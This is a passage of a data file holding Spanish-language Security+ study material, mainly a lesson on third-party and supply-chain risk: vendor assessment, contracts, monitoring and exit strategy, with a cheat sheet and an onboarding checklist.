      "El gobierno es cómo la seguridad obtiene autoridad: políticas con dientes, auditorías con alcance y cumplimiento que corresponde a obligaciones reales. El examen prueba si puedes navegar la maquinaria y conocer sus límites.",
      "Esta lección cubre la jerarquía de políticas, tipos de auditoría y evidencia, aplicabilidad regulatoria y roles de privacidad, más la verdad honesta de que el cumplimiento es un piso, no un techo."
    ]
  },
  "secplus-thirdparty-scenarios": {
    "cheatSheet": [
      [
        "Puerta de incorporación",
        "Evidencia de seguridad antes de firmar"
      ],
      [
        "Leer el SOC 2",
        "Período, excepciones, alcance: no solo la carta"
      ],
      [
        "MSA / SOW / SLA",
        "Términos / trabajo / desempeño medible"
      ],
      [
        "Cláusula de datos",
        "Son tuyos; devolución + destrucción certificada a la salida"
      ],
      [
        "Cuartas partes",
        "Divulgación + derechos de aprobación"
      ],
      [
        "Aviso de brecha",
        "Ventana contratada (p. ej., 72 h)"
      ],
      [
        "Créditos SLA",
        "Reembolsos, no continuidad: consigue derechos de salida"
      ],
      [
        "BIA → proveedores",
        "Clasificar por impacto RTO/RPO"
      ],
      [
        "Estrategia de salida",
        "Exportación probada antes de necesitarla"
      ],
      [
        "Responsabilidad compartida",
        "Tú posees datos, acceso, configuración"
      ],
      [
        "Reevaluar en",
        "Adquisición, renovación, brecha"
      ],
      [
        "Escala de diligencia",
        "Basada en riesgo, no talla única"
      ]
    ],
    "examples": [
      {
        "code": "Diligencia        Informe SOC 2 Type II, resumen de prueba de penetración, historial de brechas\nContrato          MSA, SLA (99.9%), DPA, derecho de auditoría, aviso de brecha en 72 h\nAcceso            privilegio mínimo, cuentas nombradas, MFA, fecha de vencimiento\nMonitoreo         revisión anual, cuestionario, calificaciones de seguridad\nSalida            devolución de datos y eliminación certificada",
        "explanation": "El riesgo de terceros se gestiona en todo el ciclo de vida; el contrato es donde los requisitos de seguridad se vuelven exigibles.",
        "title": "Lista de verificación de incorporación de proveedor"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-161 Rev. 1: Cybersecurity Supply Chain Risk Management Practices for Systems and Organizations",
        "url": "https://csrc.nist.gov/pubs/sp/800/161/r1/final"
      },
      {
        "title": "Supply chain security — NCSC",
        "url": "https://www.ncsc.gov.uk/collection/supply-chain-security"
      },
      {
        "title": "CIS Critical Security Controls",
        "url": "https://www.cisecurity.org/controls"
      }
    ],
    "learn": [
      {
        "body": [
          "Evalúa proveedores mientras tienes palanca: SOC 2 Type II o evidencia equivalente, lee las excepciones y el alcance, no solo la carta de opinión. Escala la revisión según el acceso a datos y la criticidad.",
          "Las cuartas partes también son tu riesgo: exige divulgación y derechos de aprobación sobre los subencargados. El código abierto recibe el mismo trato: SBOM y monitoreo de vulnerabilidades."
        ],
        "heading": "Evaluar antes de firmar"
      },
      {
        "body": [
          "MSA para términos maestros, SOW para el trabajo, SLA para desempeño medible. Exige propiedad de los datos con devolución y destrucción a la salida, ventanas de notificación de brecha y derecho de auditoría para proveedores críticos.",
          "Los créditos de SLA son reembolsos, no recuperación: negocia derechos de terminación por incumplimientos crónicos. Usa las renovaciones para subir el nivel."
        ],
        "heading": "Contratar las protecciones"
      },
      {
        "body": [
          "Una estrategia de salida probada — exportación de datos demostrada, ruta de migración, cooperación contractual — se demuestra antes de necesitarla. Clasifica proveedores por impacto BIA y reevalúa en adquisiciones.",
          "Responsabilidad compartida: el proveedor asegura la nube, tú aseguras lo que pones en ella. El almacenamiento mal configurado siempre es tu brecha."
        ],
        "heading": "Planear la salida"
      },
      {
        "body": [
          "El riesgo no termina al firmar el contrato. Los proveedores cambian de dueño, mueven datos a nuevos subencargados, sufren brechas o dejan vencer sus certificaciones. El monitoreo continuo significa recoger cada año el informe SOC 2 y leer sus excepciones, seguir las notificaciones de brecha y calificaciones de seguridad del proveedor, y reevaluar cuando crece el alcance del servicio.",
          "Clasifica proveedores por riesgo para que el esfuerzo coincida con la exposición. Un proveedor con datos personales de clientes o acceso a la red merece revisión anual y derechos contractuales de auditoría; uno que suministra muebles de oficina, no. Mantén el inventario al día: un proveedor desconocido con una clave API hacia producción es un hallazgo común tras un incidente."
        ],
        "heading": "Monitorear a un proveedor tras la incorporación"
      }
    ],
    "overview": [
      "Tu seguridad ahora depende de otras empresas: sus brechas se convierten en tus notificaciones de brecha. El examen prueba si puedes gobernar la cadena de suministro: evaluar, contratar y salir.",
      "Esta lección cubre evaluación de proveedores, instrumentos contractuales, cuartas partes, riesgo de concentración y continuidad: la estrategia de salida que demuestras antes de necesitarla."
    ]
  }
};
